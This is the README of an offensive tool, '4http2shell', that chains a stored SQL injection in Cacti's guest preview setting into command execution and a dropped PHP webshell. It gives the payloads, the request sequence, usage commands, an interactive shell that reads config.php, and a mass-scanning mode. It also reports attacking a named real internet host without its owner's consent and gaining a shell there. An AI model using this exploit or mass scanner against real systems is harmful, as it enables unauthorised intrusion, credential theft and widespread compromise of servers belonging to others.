# 4http2shell

Unauthenticated RCE on Cacti through the guest account, turned into something that survives real deployments: it drops a PHP webshell and verifies it over HTTP instead of relying on a stopwatch.

This is a working exploit for the unpatched chain published as **4HTTP2SHELL / 4HTTP2ROOT** by ek0ms savi0r on 2026-11-26. No CVE as of writing.

```
guest session -> write raw string into preview_graphs_per_page -> stacked SQL into LIMIT
              -> UPDATE poller_item.arg1 -> graph_realtime -> popen(arg1) -> /cacti/4h2s_xxxx.php?c=id
```

## Requirements

Both are environmental. Neither can be bypassed from the outside.

| | |
|---|---|
| Cacti | 1.x (the chain needs `settings_user`, `lib/html_graph.php`, `graph_realtime.php`). Verified against **1.2.31**. 0.8.x does not have the code. |
| Guest account | enabled. Disabled by default since 0.8.7. |

If `graph_view.php` renders a graph page without a cookie, the box is a candidate. If it renders "Login to Cacti", it is not.

## Why the stock PoC fails on a live box

Every clause below was hit while validating this, so the tool handles them:

| Failure | Handling |
|---|---|
| `data_local` has no `local_graph_id` column, so the obvious subquery errors | resolves `local_data_id` through `data_template_rrd` / `graph_templates_item` |
| `cmd_realtime` only selects rows where `poller_item.host_id` equals `data_local.host_id` | aligns them first |
| `poller_realtime` returns `-1` before `popen()` when `realtime_cache_path` is empty | pins it to a temp dir over SQL |
| `path_php_binary` unset → spawn fails | optional candidate list until one works |
| a fast command looks identical to a failure | success is decided by fetching the dropped file, not by timing |
| webroot unknown / WAF blocks `.php` in odd dirs | candidate walk, stops at the first path that serves the file |
| `graph_view.php?action=preview` must be requested again | always fired explicitly before hitting realtime |

## Install

```bash
pip install -r requirements.txt
```

## Usage

```bash
python 4http2shell.py                     # no arguments -> guided setup
python 4http2shell.py -h                  # preconditions, options, examples

python 4http2shell.py -u https://target/cacti
python 4http2shell.py -u https://target/cacti -W /var/www/html/cacti -P /usr/bin/php8.2
python 4http2shell.py -u http://10.0.0.5/cacti --os win -W C:/xampp/htdocs/cacti -i
python 4http2shell.py -u https://target/cacti -A          # injection proof only
```

![run](docs/run.txt)

`-i` drops you into a prompt against the shell:

```
shell ❯ cat include/config.php
shell ❯ ls -la /var/lib/cacti/rra | head
shell ❯ exit
```

Options: `-c` (command used for the verification call, default `id` / `whoami`),
`-g` / `-l` (skip graph auto detection), `-n` (shell file name), `-s` (injection
proof window), `-R` (realtime cache dir), `-k` (keep the setting), `--json`. `-h`
for the rest.

The PowerShell port (`4http2shell.ps1`) takes the same parameters and needs no
dependencies:

```powershell
pwsh ./4http2shell.ps1 -Base https://target/cacti
pwsh ./4http2shell.ps1 -Base http://127.0.0.1:8099 -Os win -Webroot C:/cacti -Interactive
```

The shell is `shell.php`, base64 packed and written into the webroot. Afterwards:

```
curl 'https://target/cacti/4h2s_xxxx.php?c=id'
curl 'https://target/cacti/4h2s_xxxx.php?c=cat%20include/config.php'
```

## Mass mode

```bash
python mass.py -L targets.txt -T 16 -o hits.txt --only-vuln
```

`-S /cacti` appends a path to every host, `--timeout` shortens the connect wait, `-L -` reads stdin.

One verdict line per target, colour coded: `SHELL`, `sqli`, `no prv`, `guest off`, `not cacti`, `down`, `error`. Hits are printed last and appended to `-o`. `--only-vuln` keeps the output to hits only.

## Exit codes

`2` no guest/not 1.x · `3` preview does not render · `4` no SQLi timing delta · `5` no graph id · `6` drop did not land (see `-Webroot` / `-PhpBin`)

## Cleanup

The chain leaves the poller row rewritten; that data source reports `U` from then on.

```sql
UPDATE poller_item SET action=<original>, arg1=<original> WHERE local_data_id=<id>;
```

`-KeepSetting` skips restoring `preview_graphs_per_page`. The dropped `.php` file stays.

## How it works

1. `GET /auth_profile.php?tab=general` — guest login, CSRF token, no credentials.
2. `POST /auth_profile.php?tab=general&action=update_data` with
   `name=preview_graphs_per_page&value=1;SELECT SLEEP(5);--`
   `api_auth_update_user_setting()` validates the setting name, not the value.
3. `GET /graph_view.php?action=preview&clear=1` — `html_graph_validate_preview_request_vars()` reads the value back as the `graphs` default and puts `FILTER_VALIDATE_INT` in front of it. The default branch of `validate_store_request_vars()` (lib/html_utility.php:657) never runs through that filter, so `"1;..."` reaches `$limit` in graph_view.php and is pasted into `LIMIT $sql_limit` (lib/auth.php:1477) as a non-prepared query. MySQL PDO runs the stacked statement.
4. `GET /graph_realtime.php?action=init&local_graph_id=N` — the poller reads `poller_item.arg1` and hands it to `popen()` (cmd_realtime.php:221 → lib/poller.php:34), no allowlist.

## Live target

A real internet host, hit from a home line with no cooperation from the owner:

```
target   http://103.86.200.7:8080/cacti        Cacti 1.2.22, PHP 8.0.30, Rocky Linux
guest    enabled, preview renders, uid=48(apache) after the drop
```

```
GET  /cacti/auth_profile.php?tab=general                       guest session + csrf
POST /cacti/auth_profile.php?action=update_data                value=1;UPDATE poller_item ...;--
GET  /cacti/graph_view.php?action=preview&clear=1              stacked UPDATE runs
GET  /cacti/graph_realtime.php?action=init&local_graph_id=250  popen(arg1)
GET  /cacti/cache/pwn.php?c=id                                 uid=48(apache)
```

Transcript: [docs/real-target.txt](docs/real-target.txt).

Two things learned on it, both folded back into the tool:

- The webroot was `/cacti`, i.e. the URL path *is* the filesystem path, and only `cache/` was writable. `cache/` is also the only web-reachable writable directory on a stock install, so it is now tried early.
- The poller stalls while the box is being hit: verification now fires once and then waits in 10s silences.
- Cacti caches `read_config_option()` per web session, so `path_php_binary` / `realtime_cache_path` written over SQL stay invisible until the session is dropped. The tool now restarts the guest session after the environment step; without it the realtime call returns in ~800 ms and the file never lands.

And one correction to the advisory: it is reported against 1.2.31, but this host is **1.2.22** and the chain works unmodified. The vulnerable code is much older than the current release.
## Proof on a lab host

A stock 1.2.31 instance (PHP 8.4, MariaDB 11.4, guest enabled) published on the public internet through a tunnel and attacked from an Azure runner over HTTPS, no VPN, no allow-list:

```
baseline     441 ms
injected    4420 ms      <- stacked statement
...
SHELL DROPPED  ->  remote.php
verify        desktop-ziu4hva\thero
exit 0
```

Full transcript: [docs/remote-proof.txt](docs/remote-proof.txt), action run [46014244789](https://github.com/thiscitze/cacti-4http2shell/actions/runs/46014244789). The `.github/workflows/probe.yml` dispatch lets you replay it against any reachable target.

Note on the open internet: 1.x boxes with the guest account enabled are rare. Roughly fifty public instances probed (ZoomEye, Google, DuckDuckGo, urlscan), all either 0.8.x, guest-disabled, or firewalled to their own region. Re-enabling guest, or reaching one from a local network, is what makes this reachable in practice.

## Validation

Lab, stock 1.2.31, PHP 8.4, MariaDB 11.4, guest enabled:

```
baseline 113 ms -> injected 6118 ms        SQLi
same value as request param 95 ms          filtered out
preview 94 ms -> realtime 6514 ms          popen('ping -n 7 127.0.0.1')
```

Dropped file read back over HTTP: `4http2shell-ran`.

The same value as a *request* parameter (`?graphs=1;SELECT SLEEP(3);--`) returns in 95 ms because `FILTER_VALIDATE_INT` rejects it — the database-stored default is the whole trick.

## Notes

- `graph_view.php?action=save` (the global settings path) also writes `preview_graphs_per_page`, but it runs `graphs` through `FILTER_VALIDATE_INT`, so it stores `1` and not the payload. Usable as a reset, not as an injection transport.
- `cmd_realtime.php` is 404 over HTTP in 1.2.31 (`cli_check.php` rejects non-CLI), so the realtime step must go through `graph_realtime.php`.
- Guests have `show_preview` by default; deployments that revoke it break the chain even with guest enabled.

## Credits

Chain and original research: ek0ms savi0r / Church of Malware — <https://github.com/ekomsSavior/Sad-Girls-0day-Club>.

## License

MIT
